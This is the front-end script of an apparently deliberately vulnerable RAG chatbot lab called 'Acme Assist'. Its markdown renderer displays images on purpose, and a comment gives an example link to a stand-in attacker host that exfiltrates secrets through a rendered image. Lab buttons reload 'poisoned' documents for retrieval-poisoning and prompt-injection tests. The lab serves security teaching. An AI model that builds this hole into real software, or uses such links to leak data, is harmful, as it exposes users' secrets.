// Acme Assist chat UI. Plain JS, no build step.
(() => {
  const ROLE_LEVEL = { guest: 0, customer: 0, public: 0, employee: 1, manager: 2 };
  const $ = (id) => document.getElementById(id);
  const els = {
    messages: $("messages"), form: $("composer"), input: $("input"), send: $("send"),
    persona: $("persona"), personaHint: $("persona-hint"), status: $("status"),
    showDebug: $("show-debug"), labOutput: $("lab-output"),
  };

  let users = [];
  let sessionId = null;

  const store = {
    get(key) { try { return localStorage.getItem(key); } catch { return null; } },
    set(key, value) { try { localStorage.setItem(key, value); } catch { /* storage unavailable */ } },
  };

  const currentUser = () => users.find((u) => u.user_id === els.persona.value);

  function escapeHtml(text) {
    return text.replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
  }

  // Minimal markdown. HTML is escaped first, so no script injection, but images ARE rendered.
  // That is deliberate: a reply containing ![x](http://attacker/?d=secret) makes the browser
  // send the data out (markdown-image exfiltration, see VULNERABILITIES.md).
  function renderMarkdown(text) {
    let html = escapeHtml(text);
    html = html.replace(/!\[([^\]]*)\]\((https?:\/\/[^\s)]+)\)/g, '<img alt="$1" src="$2">');
    html = html.replace(/\[([^\]]+)\]\((https?:\/\/[^\s)]+)\)/g, '<a href="$2" target="_blank" rel="noopener">$1</a>');
    html = html.replace(/`([^`]+)`/g, "<code>$1</code>");
    html = html.replace(/\*\*([^*]+)\*\*/g, "<strong>$1</strong>");
    html = html.replace(/(?:^|\n)((?:[-*] .*(?:\n|$))+)/g, (_, block) => {
      const items = block.trim().split("\n").map((l) => `<li>${l.replace(/^[-*] /, "")}</li>`).join("");
      return `\n<ul>${items}</ul>\n`;
    });
    return html.replace(/\n/g, "<br>").replace(/<br>(<\/?ul>)/g, "$1").replace(/(<\/?ul>)<br>/g, "$1");
  }

  function addMessage(kind, content, { html = false } = {}) {
    const div = document.createElement("div");
    div.className = `msg ${kind}`;
    if (html) div.innerHTML = content; else div.textContent = content;
    els.messages.appendChild(div);
    els.messages.scrollTop = els.messages.scrollHeight;
    return div;
  }

  function renderDebug(debug, user) {
    if (!debug) return null;
    const details = document.createElement("details");
    details.className = "debug";
    details.hidden = !els.showDebug.checked;
    const level = ROLE_LEVEL[user.role] ?? 0;
    const over = debug.sources.filter((s) => (ROLE_LEVEL[s.role] ?? 0) > level).length;
    const parts = [`${debug.sources.length} sources`];
    if (over) parts.push(`${over} above your role`);
    if (debug.tool_calls.length) parts.push(`${debug.tool_calls.length} tool call(s)`);
    if (debug.blocked_by) parts.push(`blocked by ${debug.blocked_by}`);
    parts.push(`${debug.latency_ms} ms`);

    const sourceRows = debug.sources.map((s) => {
      const cls = (ROLE_LEVEL[s.role] ?? 0) > level ? "badge over" : "badge";
      return `<tr><td>${escapeHtml(s.chunk_id)}</td><td>${escapeHtml(s.title || "")}</td><td><span class="${cls}">${escapeHtml(s.role)}</span></td><td>${s.score ?? ""}</td></tr>`;
    }).join("");
    const toolBlocks = debug.tool_calls.map((t) => {
      const status = t.allowed ? "" : ` <span class="badge denied">denied: ${escapeHtml(t.deny_reason || "")}</span>`;
      return `<div><strong>${escapeHtml(t.name)}</strong>${status}<pre>${escapeHtml(JSON.stringify(t.arguments, null, 2))}</pre><pre>${escapeHtml(JSON.stringify(t.result, null, 2))}</pre></div>`;
    }).join("");

    details.innerHTML =
      `<summary>${escapeHtml(parts.join(" · "))}</summary>` +
      (sourceRows ? `<table><thead><tr><th>Chunk</th><th>Document</th><th>Role</th><th>Score</th></tr></thead><tbody>${sourceRows}</tbody></table>` : "") +
      toolBlocks;
    return details;
  }

  async function api(path, options = {}) {
    const user = currentUser();
    const headers = { "Content-Type": "application/json", ...(options.headers || {}) };
    if (user) headers.Authorization = `Bearer ${user.token}`;
    const resp = await fetch(path, { ...options, headers });
    const body = await resp.json().catch(() => ({}));
    if (!resp.ok) throw new Error(body.detail || `HTTP ${resp.status}`);
    return body;
  }

  async function sendMessage(text) {
    const user = currentUser();
    addMessage("user", text);
    const typing = addMessage("bot", "Acme Assist is typing…");
    typing.classList.add("typing");
    els.send.disabled = true;
    try {
      const data = await api("/chat", { method: "POST", body: JSON.stringify({ message: text, session_id: sessionId }) });
      sessionId = data.session_id;
      typing.remove();
      const bubble = addMessage("bot", renderMarkdown(data.reply), { html: true });
      if (data.blocked) bubble.classList.add("blocked");
      const dbg = renderDebug(data.debug, user);
      if (dbg) bubble.appendChild(dbg);
    } catch (err) {
      typing.remove();
      addMessage("error", `Error: ${err.message}`);
    } finally {
      els.send.disabled = false;
      els.messages.scrollTop = els.messages.scrollHeight;
    }
  }

  function startConversation() {
    sessionId = null;
    els.messages.innerHTML = "";
    const user = currentUser();
    if (user) {
      els.personaHint.textContent = `Role: ${user.role}. The server decides what this role may see.`;
      addMessage("system", `New conversation as ${user.name} (${user.role})`);
      addMessage("bot", renderMarkdown(`Hi ${user.name.split(" ")[0]}! I'm **Acme Assist**. How can I help you today?`), { html: true });
    }
  }

  async function checkHealth() {
    try {
      const h = await fetch("/health").then((r) => r.json());
      const llm = h.llm || {};
      els.status.textContent = h.ok ? `${llm.provider}: ${llm.model} · ${h.chunks_indexed} chunks` : (llm.error || "not ready");
      els.status.className = `status ${h.ok ? "ok" : "bad"}`;
      els.status.title = JSON.stringify(h, null, 2);
    } catch {
      els.status.textContent = "backend offline";
      els.status.className = "status bad";
    }
  }

  async function labAction(path, method = "GET") {
    els.labOutput.hidden = false;
    els.labOutput.textContent = "…";
    try {
      const data = await api(path, { method });
      els.labOutput.textContent = JSON.stringify(data, null, 2);
      if (path.startsWith("/lab/reingest") || path === "/lab/reset") checkHealth();
      if (path === "/lab/reset") startConversation();
    } catch (err) {
      els.labOutput.textContent = `Error: ${err.message}`;
    }
  }

  async function init() {
    try {
      users = await fetch("/lab/users").then((r) => { if (!r.ok) throw new Error(); return r.json(); });
    } catch {
      addMessage("error", "Could not load demo users from /lab/users (is LAB_MODE on?).");
      return;
    }
    els.persona.innerHTML = users.map((u) => `<option value="${escapeHtml(u.user_id)}">${escapeHtml(u.name)} (${escapeHtml(u.role)})</option>`).join("");
    const saved = store.get("acme-persona");
    if (saved && users.some((u) => u.user_id === saved)) els.persona.value = saved;
    startConversation();
    checkHealth();
  }

  els.form.addEventListener("submit", (e) => {
    e.preventDefault();
    const text = els.input.value.trim();
    if (!text || els.send.disabled) return;
    els.input.value = "";
    els.input.style.height = "auto";
    sendMessage(text);
  });
  els.input.addEventListener("keydown", (e) => {
    if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); els.form.requestSubmit(); }
  });
  els.input.addEventListener("input", () => {
    els.input.style.height = "auto";
    els.input.style.height = `${Math.min(els.input.scrollHeight, 160)}px`;
  });
  els.persona.addEventListener("change", () => { store.set("acme-persona", els.persona.value); startConversation(); });
  $("new-session").addEventListener("click", startConversation);
  $("suggestions").addEventListener("click", (e) => {
    if (e.target.tagName === "BUTTON" && !els.send.disabled) sendMessage(e.target.textContent);
  });
  els.showDebug.addEventListener("change", () => {
    document.querySelectorAll(".debug").forEach((d) => { d.hidden = !els.showDebug.checked; });
  });
  $("show-refunds").addEventListener("click", () => labAction("/lab/refunds"));
  $("reingest-poisoned").addEventListener("click", () => labAction("/lab/reingest?with_poisoned=true", "POST"));
  $("reingest-clean").addEventListener("click", () => labAction("/lab/reingest?with_poisoned=false", "POST"));
  $("reset-lab").addEventListener("click", () => labAction("/lab/reset", "POST"));

  init();
})();
